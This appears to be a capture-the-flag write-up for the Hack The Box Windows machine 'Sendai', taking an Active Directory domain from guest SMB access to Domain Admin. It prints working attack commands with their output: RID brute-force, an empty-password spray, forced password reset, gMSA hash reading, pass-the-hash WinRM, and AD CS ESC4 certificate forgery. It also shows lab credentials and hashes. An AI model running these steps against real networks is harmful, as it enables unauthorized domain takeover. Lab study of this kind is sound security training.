# HTB Sendai — WriteUp

> **Difficulty:** Medium · **OS:** Windows

Sendai is an Active Directory box that starts from an anonymous SMB session and
ends at Domain Admin. The path runs through a readable company share, a RID
brute-force, an expired-password reset, a BloodHound chain into a gMSA account,
plaintext credentials hidden in a service's `ImagePath`, and finally an AD CS
ESC4 misconfiguration abused to forge an `Administrator` certificate.

**Attack path:** Guest null session → `sendai` share → RID brute → empty-password
spray → `STATUS_PASSWORD_MUST_CHANGE` on `thomas.powell` → password reset →
BloodHound `Support` → GenericAll on `ADMSVC` → ReadGMSAPassword `mgtsvc$` → WinRM
→ service `ImagePath` creds `clifford.davey` → `CA-Operators` → AD CS ESC4 → forged
`administrator` cert → `Administrator`.

---

## Enumeration

```bash
[raiden@arch Sendai]$ sudo nmap 10.129.234.66 -sCV --min-rate 1000 -p- -oN ini-scan 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-11-27 21:16 +0530
Nmap scan report for 10.129.234.66
Host is up (0.12s latency).
Not shown: 65512 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
|_http-server-header: Microsoft-IIS/10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-27 15:49:19Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: sendai.vl, Site: Default-First-Site-Name)
|_ssl-date: 2026-11-27T15:50:36+00:00; -1m47s from scanner time.
| ssl-cert: Subject: commonName=dc.sendai.vl
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sendai.vl, Site: Default-First-Site-Name)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sendai.vl, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sendai.vl, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

A standard AD DC. Add `dc.sendai.vl` and `sendai.vl` to `/etc/hosts`.

## SMB: Guest null session

The `Guest` account is enabled with no password, which is enough to list shares.

```bash
[raiden@arch Sendai]$ nxc smb dc.sendai.vl -u 'Guest' -p '' --shares
SMB         10.129.234.66   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:sendai.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.66   445    DC               [+] sendai.vl\Guest: 
SMB         10.129.234.66   445    DC               [*] Enumerated shares
SMB         10.129.234.66   445    DC               Share           Permissions            Remark
SMB         10.129.234.66   445    DC               -----           -----------            ------
SMB         10.129.234.66   445    DC               ADMIN$                                 Remote Admin
SMB         10.129.234.66   445    DC               C$                                     Default share
SMB         10.129.234.66   445    DC               config                                 
SMB         10.129.234.66   445    DC               IPC$            READ                   Remote IPC
SMB         10.129.234.66   445    DC               NETLOGON                               Logon server share 
SMB         10.129.234.66   445    DC               sendai          READ                   company share
SMB         10.129.234.66   445    DC               SYSVOL                                 Logon server share 
SMB         10.129.234.66   445    DC               Users           READ
```

The `sendai` company share is readable. Pull everything down:

```bash
[raiden@arch sendai]$ smbclient -N \\\\sendai.vl\\sendai 
Try "help" to get a list of possible commands.
smb: \> recurse on
smb: \> prompt off
smb: \> mget *
getting file \incident.txt of size 1372 as incident.txt (1.8 KiloBytes/sec) (average 1.8 KiloBytes/sec)
getting file \it\Bginfo64.exe of size 2774440 as it/Bginfo64.exe (445.7 KiloBytes/sec) (average 396.8 KiloBytes/sec)
getting file \it\PsExec64.exe of size 833472 as it/PsExec64.exe (376.0 KiloBytes/sec) (average 391.8 KiloBytes/sec)
getting file \security\guidelines.txt of size 4538 as security/guidelines.txt (7.6 KiloBytes/sec) (average 368.5 KiloBytes/sec)
```

## Users: RID brute-force

With a null session we can enumerate domain accounts over MS-RPC by walking RIDs:

```bash
[raiden@arch sendai]$ nxc smb dc.sendai.vl -u 'Guest' -p '' --rid-brute 10000 | grep TypeUser | awk '{ print $6}' | cut -d '\' -f 2 > users.txt
```

```
Administrator
Guest
krbtgt
DC$
sqlsvc
websvc
Dorothy.Jones
Kerry.Robinson
Naomi.Gardner
Anthony.Smith
Susan.Harper
Stephen.Simpson
Marie.Gallagher
Kathleen.Kelly
Norman.Baxter
Jason.Brady
Elliot.Yates
Malcolm.Smith
Lisa.Williams
Ross.Sullivan
Clifford.Davey
Declan.Jenkins
Lawrence.Grant
Leslie.Johnson
Megan.Edwards
Thomas.Powell
mgtsvc$
```

## Foothold: expired-password reset

Spraying an empty password across the user list surfaces two accounts flagged
`STATUS_PASSWORD_MUST_CHANGE`:

```bash
[raiden@arch sendai]$ nxc smb dc.sendai.vl -u users.txt -p '' --continue-on-success
...
SMB         10.129.234.66   445    DC               [-] sendai.vl\Elliot.Yates: STATUS_PASSWORD_MUST_CHANGE 
...
SMB         10.129.234.66   445    DC               [-] sendai.vl\Thomas.Powell: STATUS_PASSWORD_MUST_CHANGE 
```

Accounts in this state are in a forced password-reset scenario — we don't need
the old password to set a new one. Reset `thomas.powell` with `changepasswd.py`:

```bash
[raiden@arch sendai]$ changepasswd.py sendai.vl/thomas.powell:@dc.sendai.vl -newpass 'Password1'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

Current password: 
[*] Changing the password of sendai.vl\thomas.powell
[*] Connecting to DCE/RPC as sendai.vl\thomas.powell
[!] Password is expired or must be changed, trying to bind with a null session.
[*] Connecting to DCE/RPC as null session
[*] Password was changed successfully.
```

We now have valid domain credentials: `thomas.powell:Password1`.

## BloodHound: Support → ADMSVC → mgtsvc$

```bash
[raiden@arch sendai]$ bloodhound-python -u 'thomas.powell' -p 'Password1' -d sendai.vl --zip -c All -dc dc.sendai.vl -ns 10.129.234.66
```

![[Screenshot_20261127_221356.png]]

`thomas.powell` is a member of the **Support** group, which has **GenericAll**
over the **ADMSVC** group. `ADMSVC` in turn has **ReadGMSAPassword** over the
**MGTSVC$** gMSA, and `mgtsvc$` is a member of **Remote Management Users**.

GenericAll over a group means we can add ourselves to it:

```bash
[raiden@arch Sendai]$ bloodyad --host 10.129.234.66 -u thomas.powell -p "Password1" -d sendai.vl add groupMember ADMSVC thomas.powell
[+] thomas.powell added to ADMSVC
```

Now `thomas.powell` can read the gMSA password of `mgtsvc$`:

```bash
[raiden@arch Sendai]$ nxc ldap dc.sendai.vl -u thomas.powell -p 'Password1' --gmsa
LDAP        10.129.234.66   389    DC               [+] sendai.vl\thomas.powell:Password1 
LDAP        10.129.234.66   389    DC               [*] Getting GMSA Passwords
LDAP        10.129.234.66   389    DC               Account: mgtsvc$              NTLM: c481602e0e3e26f32cc8bd47619a3db0     PrincipalsAllowedToReadPassword: admsvc
```

## Shell as mgtsvc$

`mgtsvc$` is in Remote Management Users, so the NTLM hash gets us a WinRM shell:

```bash
[raiden@arch Sendai]$ evil-winrm -i 10.129.234.66 -u 'mgtsvc$' -H 'c481602e0e3e26f32cc8bd47619a3db0'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\mgtsvc$\Documents>
```

```bash
*Evil-WinRM* PS C:\Users\mgtsvc$\Documents> type C:\user.txt
fff335936142d21a6fa44123b897cd3e
```

## Lateral movement: creds in a service ImagePath

Windows stores Service Control Manager configuration under
`HKLM\SYSTEM\CurrentControlSet\Services`. Dumping every service's `ImagePath`
and filtering out the noise reveals a service launched with inline credentials:

```bash
*Evil-WinRM* PS C:\Users\mgtsvc$\Documents> Get-ChildItem HKLM:SYSTEM\CurrentControlSet\Services | Get-ItemProperty | Select-Object ImagePath | select-string -NotMatch "svchost.exe" | select-string "exe"
...
@{ImagePath=C:\WINDOWS\helpdesk.exe -u clifford.davey -p RFmoB2WplgE_3p -k netsvcs}
...
```

Cleartext credentials: `clifford.davey:RFmoB2WplgE_3p`.

```bash
[raiden@arch Sendai]$ nxc smb dc.sendai.vl -u clifford.davey -p 'RFmoB2WplgE_3p'
SMB         10.129.234.66   445    DC               [+] sendai.vl\clifford.davey:RFmoB2WplgE_3p
```

## AD CS: ESC4 on SENDAICOMPUTER

![[Screenshot_20261127_225154.png]]

`clifford.davey` is a member of **CA-Operators**, which has **GenericAll** over
the **SendaiComputer** certificate template.

![[Screenshot_20261127_232341.png]]

Certipy confirms the template is vulnerable to **ESC4** — write access over the
template object lets us rewrite its configuration into an exploitable state:

```bash
[raiden@arch Sendai]$ certipy find -u 'clifford.davey@sendai.vl' -p 'RFmoB2WplgE_3p' -dc-ip 10.129.234.66 -vulnerable -enabled
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Retrieving CA configuration for 'sendai-DC-CA' via RRP
[*] Successfully retrieved CA configuration for 'sendai-DC-CA'
[*] Saving JSON output to '20261127234118_Certipy.json'
```

![[Screenshot_20261127_234216 1.png]]

## Privilege escalation: forging an Administrator certificate

With ESC4 we overwrite the template with a default (ESC1-style) configuration,
making it enrollable and allowing an arbitrary SAN:

```bash
[raiden@arch Sendai]$ certipy template -u 'clifford.davey@sendai.vl' -p 'RFmoB2WplgE_3p' -dc-ip 10.129.234.66 -template SENDAICOMPUTER -write-default-configuration -save-configuration sendaicomputer.json
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Updating certificate template 'SendaiComputer'
[*] Successfully updated 'SendaiComputer'
```

Request a certificate as the domain `administrator`, supplying their UPN and SID:

```bash
[raiden@arch Sendai]$ certipy req -u 'clifford.davey' -p 'RFmoB2WplgE_3p' -dc-ip 10.129.234.66 -target 'dc.sendai.vl' -ca 'sendai-DC-CA' -template SENDAICOMPUTER -upn 'administrator' -sid 'S-1-5-21-3085872742-570972823-736764132-500' -timeout 60
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 6
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator'
[*] Certificate object SID is 'S-1-5-21-3085872742-570972823-736764132-500'
[*] Saving certificate and private key to 'administrator.pfx'
```

Authenticate with the forged certificate to an LDAP shell and add our user to
**Domain Admins**:

```bash
[raiden@arch Sendai]$ certipy auth -pfx administrator.pfx -dc-ip 10.129.234.66 -ldap-shell
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator'
[*]     SAN URL SID: 'S-1-5-21-3085872742-570972823-736764132-500'
[*] Connecting to 'ldaps://10.129.234.66:636'
[*] Authenticated to '10.129.234.66' as: 'u:SENDAI\\Administrator'
Type help for list of commands

# add_user_to_group clifford.davey "Domain Admins"
Adding user: Clifford Davey to group Domain Admins result: OK
```

## Domain Admin

`clifford.davey` is now a Domain Admin, so WinRM gives us the root flag:

```bash
[raiden@arch Sendai]$ evil-winrm -i 10.129.234.66 -u clifford.davey -p RFmoB2WplgE_3p

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\Clifford.Davey\Documents> type C:\Users\Administrator\Desktop\root.txt
1bc134a7b4ae19fcc072082026d991cf
```
